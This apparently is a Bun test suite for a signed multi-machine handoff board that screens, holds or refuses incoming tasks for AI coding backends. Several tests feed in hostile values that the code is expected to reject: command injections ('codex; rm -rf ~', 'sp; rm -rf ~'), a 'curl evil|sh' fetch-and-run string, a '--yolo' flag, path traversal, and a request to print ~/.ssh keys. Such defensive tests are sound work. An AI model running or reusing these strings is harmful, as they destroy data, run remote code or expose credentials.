import { afterAll, beforeAll, expect, mock, test } from "bun:test";
import { mkdtempSync } from "node:fs";
import { tmpdir } from "node:os";
import { dir } from "./keys-env";

const tmp = mkdtempSync(`${tmpdir()}/hc-board-`);
process.env.HERDR_CHAT_BOARD = `${tmp}/board.db`;
process.env.HERDR_CHAT_BOARD_FILES = `${tmp}/files`;
process.env.HERDR_CHAT_AUDIT = `${dir}/audit-board.jsonl`;
let verdict: string | null = null;
const realScreen = await import("../src/screen");
mock.module("../src/screen", () => ({ ...realScreen, screen: async () => verdict }));
const k = await import("../src/keys");
const board = await import("../src/board");
const was = process.env.HERDR_MACHINE;

// Every member here shares this process's key, so a message "from munin" is signed with it.
async function from(machine: string, fields: Record<string, unknown>) {
  const m: any = { v: 1, id: `20261214T120000-${Math.random().toString(16).slice(2, 6)}`, from: machine, to: "mac", created: new Date().toISOString(), body: "do the thing", hops: 0, ...fields };
  m.sig = await k.signAs(Object.fromEntries(Object.entries(m).filter(([key]) => key !== "sig")));
  return m;
}

const settled = async (id: string) => { for (let i = 0; i < 50 && ["arrived", "screening", "fetching"].includes(board.get(id)?.state.status ?? ""); i++) await Bun.sleep(5); return board.get(id)!.state; };

beforeAll(async () => {
  process.env.HERDR_MACHINE = "mac";
  const pub = k.publicKeys();
  await Bun.sleep(2);
  k.setMembers(await k.signMembers([{ machine: "mac", ...pub }, { machine: "munin", ...pub }, { machine: "laptop", ...pub }]));
});

afterAll(() => { if (was === undefined) delete process.env.HERDR_MACHINE; else process.env.HERDR_MACHINE = was; });

test("handoffs to an engine that approves everything wait for you", async () => {
  board._test.setApproveAll(true);
  const m = await from("munin", {});
  expect(board.receive("munin", { msg: m })).toEqual({ ok: true });
  expect((await settled(m.id)).status).toBe("held");
  expect(board.inbox().some((e) => e.id === m.id)).toBe(false);
  expect(() => board.listenerSet(m.id, { status: "running" })).toThrow(/isn't open/);
  expect(() => board.listenerSet(m.id, { held: null })).toThrow(/can't be set/);
  await board.approve(m.id, true);
  expect(board.inbox().some((e) => e.id === m.id)).toBe(true);
});

test("a rejected handoff answers its sender with failed", async () => {
  board._test.setApproveAll(true);
  const m = await from("munin", {});
  board.receive("munin", { msg: m });
  await settled(m.id);
  await board.approve(m.id, false, "not now");
  expect(board.get(m.id)!.state.status).toBe("rejected");
  const reply = board.list({ re: m.id, all: true })[0]!;
  expect(reply.result).toBe("failed");
  expect(reply.to).toBe("munin");
});

test("elsewhere the screen decides whether a handoff starts or is held", async () => {
  board._test.setApproveAll(false);
  verdict = null;
  const ok = await from("munin", {});
  board.receive("munin", { msg: ok });
  expect((await settled(ok.id)).status).toBe("open");
  verdict = "asks to print ~/.ssh keys";
  const bad = await from("munin", {});
  board.receive("munin", { msg: bad });
  const st = await settled(bad.id);
  expect(st.status).toBe("held");
  expect(st.held).toContain("~/.ssh");
});

test("past the hop limit a handoff is held without asking the screen", async () => {
  board._test.setApproveAll(false);
  verdict = null;
  const m = await from("munin", { hops: board.MAX_HOPS + 1 });
  board.receive("munin", { msg: m });
  expect((await settled(m.id)).held).toMatch(/handoffs deep/);
});

test("forged, misaddressed and tampered messages are refused", async () => {
  const m = await from("munin", {});
  expect(board.receive("laptop", { msg: m })).toEqual({ error: "sender doesn't match the hub's" });
  expect(board.receive("munin", { msg: { ...m, body: "something else" } })).toMatchObject({ error: expect.stringMatching(/doesn't verify/) });
  expect(board.receive("munin", { msg: await from("munin", { to: "laptop" }) })).toMatchObject({ error: "not for mac" });
  expect(board.receive("evil", { msg: await from("evil", {}) })).toMatchObject({ error: expect.stringMatching(/doesn't verify/) });
});

test("only the machine a handoff went to can reply, and only its sender can close it", async () => {
  const out = await board.post({ to: "munin", body: "build it" });
  expect(board.receive("laptop", { msg: await from("laptop", { re: out.id, result: "done" }) })).toMatchObject({ error: expect.stringMatching(/wasn't sent/) });
  expect(board.receive("munin", { msg: await from("munin", { re: out.id, result: "update", to: "mac/chat:someone-else" }) })).toMatchObject({ error: expect.stringMatching(/different chat/) });
  expect(board.receive("munin", { msg: await from("munin", { re: out.id, result: "update", kind: "orchestrated", to: out.from }) })).toMatchObject({ error: expect.stringMatching(/different chat or kind/) });
  const reply = await from("munin", { re: out.id, result: "done", to: out.from });
  expect(board.receive("munin", { msg: reply })).toEqual({ ok: true });
  expect(board.get(out.id)!.state.status).toBe("done");
  board._test.setApproveAll(false);
  verdict = null;
  const h = await from("munin", {});
  board.receive("munin", { msg: h });
  await settled(h.id);
  expect(board.receive("laptop", { msg: await from("laptop", { close: h.id }) })).toMatchObject({ error: expect.stringMatching(/didn't send/) });
  expect(board.receive("munin", { msg: await from("munin", { close: h.id }) })).toEqual({ ok: true });
});

test("a chat started by a handoff passes its depth on", async () => {
  board._test.setApproveAll(false);
  const first = await board.post({ to: "mac", body: "a" });
  const second = await board.post({ to: "munin", body: "b", parent: `board:${first.id}` });
  const third = await board.post({ to: "munin", body: "c", parent: `board:${second.id}` });
  expect([first.hops, second.hops, third.hops]).toEqual([0, 1, 2]);
});

test("a handoff can name the backend that runs it, and nothing else in that field", async () => {
  expect((await board.post({ to: "munin", body: "a", backend: "codex" })).backend).toBe("codex");
  await expect(board.post({ to: "munin", body: "a", backend: "codex; rm -rf ~" })).rejects.toThrow(/bad backend/);
  expect(board.receive("munin", { msg: await from("munin", { backend: "Codex --yolo" }) })).toMatchObject({ error: expect.stringMatching(/bad backend/) });
  expect(board.receive("munin", { msg: await from("munin", { backend: "codex" }) })).toEqual({ ok: true });
});

test("attachments are served in chunks to the machine they were sent to, and nobody else", async () => {
  const { writeFileSync } = require("node:fs");
  writeFileSync(`${tmp}/notes.txt`, "x".repeat(5000));
  const out = await board.post({ to: "munin", body: "see attached", attach: [`${tmp}/notes.txt`] });
  const f = out.files![0]!;
  expect(f).toMatchObject({ name: "notes.txt", size: 5000 });
  expect(Buffer.from(board.serveFile("munin", { id: out.id, hash: f.hash, offset: 0 }).data!, "base64").length).toBe(5000);
  expect(board.serveFile("laptop", { id: out.id, hash: f.hash, offset: 0 })).toEqual({ error: "no such attachment for you" });
  expect(board.serveFile("munin", { id: out.id, hash: "0".repeat(64), offset: 0 })).toEqual({ error: "no such attachment for you" });
});

test("a worker can't reply to a reply, to an ended handoff, or to an imported record", async () => {
  board._test.setApproveAll(false);
  verdict = null;
  const h = await from("munin", { kind: "orchestrated", to: "mac" });
  board.receive("munin", { msg: h });
  await settled(h.id);
  const mine = await board.post({ to: "munin/chat:x", re: h.id, result: "update", kind: "orchestrated", body: "progress" });
  expect(board.receive("munin", { msg: await from("munin", { re: mine.id, result: "update", kind: "orchestrated", to: mine.from }) })).toMatchObject({ error: expect.stringMatching(/isn't a handoff from here/) });
  const once = await board.post({ to: "munin", body: "one-off" });
  expect(board.receive("munin", { msg: await from("munin", { re: once.id, result: "done", to: once.from }) })).toEqual({ ok: true });
  expect(board.receive("munin", { msg: await from("munin", { re: once.id, result: "done", to: once.from }) })).toMatchObject({ error: expect.stringMatching(/has ended/) });
  board.importLegacy({ id: "20261201T000000-aaaa", from: "mac/chat:victim", to: "munin", created: "2026-12-01T00:00:00Z", body: "old", kind: "orchestrated", state: { status: "running", pane: "chat:victim" } } as any);
  expect(board.get("20261201T000000-aaaa")!.state.pane).toBeUndefined();
  expect(board.receive("munin", { msg: await from("munin", { re: "20261201T000000-aaaa", result: "update", kind: "orchestrated", to: "mac/chat:victim" }) })).toMatchObject({ error: expect.stringMatching(/isn't a handoff from here/) });
});

test("imports and arrivals with odd ids or addresses are refused", async () => {
  expect(board.importLegacy({ id: "../../../..", from: "munin", to: "mac", created: "2020-01-01T00:00:00Z", body: "x", state: { status: "done" } } as any)).toBe(false);
  expect(board.receive("munin", { msg: await from("munin", { from: "munin/x; curl evil|sh #" }) })).toEqual({ error: "not a board message" });
  expect(board.receive("munin", { msg: await from("munin", { files: [{ name: "big.bin", hash: "a".repeat(64), size: 10 ** 12 }] }) })).toMatchObject({ error: expect.stringMatching(/bad attachments/) });
});

test("a handoff can name the space its chat opens in, and only a space id", async () => {
  expect((await board.post({ to: "munin", body: "a", space: "sp895ad41d8ad9eb8dae52b82f40739299" })).space).toBe("sp895ad41d8ad9eb8dae52b82f40739299");
  await expect(board.post({ to: "munin", body: "a", space: "../etc" })).rejects.toThrow(/bad space/);
  expect(board.receive("munin", { msg: await from("munin", { space: "sp; rm -rf ~" }) })).toMatchObject({ error: expect.stringMatching(/bad space/) });
});
